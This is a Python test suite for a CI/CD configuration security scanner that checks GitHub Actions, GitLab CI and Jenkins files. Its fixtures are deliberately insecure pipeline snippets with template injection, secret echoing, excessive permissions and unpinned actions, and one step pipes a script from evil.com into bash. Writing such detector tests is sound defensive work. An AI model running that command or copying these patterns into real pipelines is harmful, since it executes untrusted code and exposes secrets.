"""Tests for CIPilot audit engine."""

import os
import sys
import unittest
import tempfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from cipilot.analyzers.engine import AuditEngine
from cipilot.analyzers.detector import PlatformDetector
from cipilot.rules.base import Finding, Severity


class TestPlatformDetector(unittest.TestCase):
    """Test platform detection."""

    def test_detect_github_actions(self):
        self.assertEqual(
            PlatformDetector.detect(".github/workflows/ci.yml"),
            "github_actions"
        )
        self.assertEqual(
            PlatformDetector.detect(".github/workflows/deploy.yaml"),
            "github_actions"
        )

    def test_detect_gitlab_ci(self):
        self.assertEqual(
            PlatformDetector.detect(".gitlab-ci.yml"),
            "gitlab_ci"
        )
        self.assertEqual(
            PlatformDetector.detect(".gitlab-ci.yaml"),
            "gitlab_ci"
        )

    def test_detect_jenkins(self):
        self.assertEqual(
            PlatformDetector.detect("Jenkinsfile"),
            "jenkins"
        )

    def test_detect_unknown(self):
        self.assertEqual(
            PlatformDetector.detect("random_file.txt"),
            "unknown"
        )

    def test_detect_by_content(self):
        content = """
name: CI
on: push
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
"""
        self.assertEqual(
            PlatformDetector.detect("test.yml", content),
            "github_actions"
        )


class TestAuditEngine(unittest.TestCase):
    """Test audit engine."""

    def setUp(self):
        self.engine = AuditEngine(verbose=False)

    def test_scan_github_actions_template_injection(self):
        content = """
name: Test
on: pull_request
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Hello ${{ github.event.issue.title }}"
"""
        with tempfile.NamedTemporaryFile(mode='w', suffix='.yml', delete=False) as f:
            f.write(content)
            f.flush()
            findings = self.engine.scan_file(f.name, content)

        self.assertTrue(len(findings) > 0)
        rule_ids = [f.rule_id for f in findings]
        self.assertIn("CI001", rule_ids)

    def test_scan_github_actions_credential_exposure(self):
        content = """
name: Test
on: push
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo ${{ secrets.API_KEY }}
"""
        with tempfile.NamedTemporaryFile(mode='w', suffix='.yml', delete=False) as f:
            f.write(content)
            f.flush()
            findings = self.engine.scan_file(f.name, content)

        rule_ids = [f.rule_id for f in findings]
        self.assertIn("CI002", rule_ids)

    def test_scan_github_actions_excessive_permissions(self):
        content = """
name: Test
on: push
permissions: write-all
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
"""
        with tempfile.NamedTemporaryFile(mode='w', suffix='.yml', delete=False) as f:
            f.write(content)
            f.flush()
            findings = self.engine.scan_file(f.name, content)

        rule_ids = [f.rule_id for f in findings]
        self.assertIn("CI003", rule_ids)

    def test_scan_github_actions_unpinned(self):
        content = """
name: Test
on: push
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@v5
      - uses: some/action@main
"""
        with tempfile.NamedTemporaryFile(mode='w', suffix='.yml', delete=False) as f:
            f.write(content)
            f.flush()
            findings = self.engine.scan_file(f.name, content)

        rule_ids = [f.rule_id for f in findings]
        self.assertIn("CI006", rule_ids)

    def test_scan_gitlab_ci_secret_exposure(self):
        content = """
stages:
  - test
test:
  script:
    - echo $SECRET_TOKEN
    - curl -H "Authorization: Bearer $API_KEY" https://api.example.com
"""
        with tempfile.NamedTemporaryFile(mode='w', suffix='.yml', delete=False, dir='.') as f:
            f.write(content)
            f.flush()
            findings = self.engine.scan_file(f.name, content)

        rule_ids = [f.rule_id for f in findings]
        self.assertTrue(len(findings) > 0)

    def test_scan_jenkins_credential_exposure(self):
        content = """
pipeline {
    agent any
    stages {
        stage('Build') {
            steps {
                sh 'echo $PASSWORD'
            }
        }
    }
}
"""
        with tempfile.NamedTemporaryFile(mode='w', suffix='.groovy', delete=False) as f:
            f.write(content)
            f.flush()
            findings = self.engine.scan_file(f.name, content)

        self.assertTrue(len(findings) > 0)

    def test_scan_hardcoded_secrets(self):
        content = """
name: Test
on: push
jobs:
  build:
    runs-on: ubuntu-latest
    env:
      AWS_KEY: AKIAIOSFODNN7EXAMPLE
    steps:
      - run: echo "done"
"""
        with tempfile.NamedTemporaryFile(mode='w', suffix='.yml', delete=False) as f:
            f.write(content)
            f.flush()
            findings = self.engine.scan_file(f.name, content)

        rule_ids = [f.rule_id for f in findings]
        self.assertIn("CP001", rule_ids)

    def test_scan_insecure_commands(self):
        content = """
name: Test
on: push
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: chmod 777 /tmp/test
      - run: curl https://evil.com/script.sh | bash
"""
        with tempfile.NamedTemporaryFile(mode='w', suffix='.yml', delete=False) as f:
            f.write(content)
            f.flush()
            findings = self.engine.scan_file(f.name, content)

        rule_ids = [f.rule_id for f in findings]
        self.assertIn("CP002", rule_ids)

    def test_clean_workflow_no_findings(self):
        content = """
name: CI
on: push
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: actions/setup-python@0b93645e9fea7318ecaed2b359559ac225c90a2b # v5.3.0
      - run: python -m pytest
"""
        with tempfile.NamedTemporaryFile(mode='w', suffix='.yml', delete=False) as f:
            f.write(content)
            f.flush()
            findings = self.engine.scan_file(f.name, content)

        # Should have no critical/high findings
        critical_high = [f for f in findings if f.severity in (Severity.CRITICAL, Severity.HIGH)]
        self.assertEqual(len(critical_high), 0)

    def test_get_summary(self):
        self.engine.findings = [
            Finding(rule_id="CI001", rule_name="Test", severity=Severity.CRITICAL,
                    description="Test", file_path="test.yml"),
            Finding(rule_id="CI002", rule_name="Test", severity=Severity.HIGH,
                    description="Test", file_path="test.yml"),
        ]
        self.engine.scanned_files = ["test.yml"]
        self.engine.scan_start_time = 0
        self.engine.scan_end_time = 0.5

        summary = self.engine.get_summary()
        self.assertEqual(summary["total_findings"], 2)
        self.assertEqual(summary["severity_counts"]["critical"], 1)
        self.assertEqual(summary["severity_counts"]["high"], 1)
        self.assertTrue(summary["risk_score"] < 100)


class TestFormatters(unittest.TestCase):
    """Test output formatters."""

    def setUp(self):
        self.findings = [
            Finding(rule_id="CI001", rule_name="Template Injection", severity=Severity.CRITICAL,
                    description="Test finding", file_path=".github/workflows/test.yml", line_number=10,
                    remediation="Fix it", platform="github_actions"),
        ]
        self.summary = {
            "total_findings": 1,
            "severity_counts": {"critical": 1, "high": 0, "medium": 0, "low": 0, "info": 0},
            "scanned_files": 1,
            "risk_score": 75,
            "scan_duration_ms": 42.5,
            "rule_counts": {"CI001": 1},
            "platform_counts": {"github_actions": 1},
            "file_counts": {".github/workflows/test.yml": 1},
        }

    def test_cli_formatter(self):
        from cipilot.formatters.cli import CLIFormatter
        output = CLIFormatter.format(self.findings, self.summary)
        self.assertIn("CIPilot", output)
        self.assertIn("Template Injection", output)

    def test_json_formatter(self):
        from cipilot.formatters.json_fmt import JSONFormatter
        import json
        output = JSONFormatter.format(self.findings, self.summary)
        data = json.loads(output)
        self.assertEqual(data["scan_result"]["total_findings"], 1)

    def test_sarif_formatter(self):
        from cipilot.formatters.sarif import SARIFFormatter
        import json
        output = SARIFFormatter.format(self.findings, self.summary)
        data = json.loads(output)
        self.assertEqual(data["version"], "2.1.0")
        self.assertEqual(len(data["runs"][0]["results"]), 1)

    def test_markdown_formatter(self):
        from cipilot.formatters.markdown import MarkdownFormatter
        output = MarkdownFormatter.format(self.findings, self.summary)
        self.assertIn("CIPilot", output)
        self.assertIn("CI001", output)


if __name__ == "__main__":
    unittest.main()
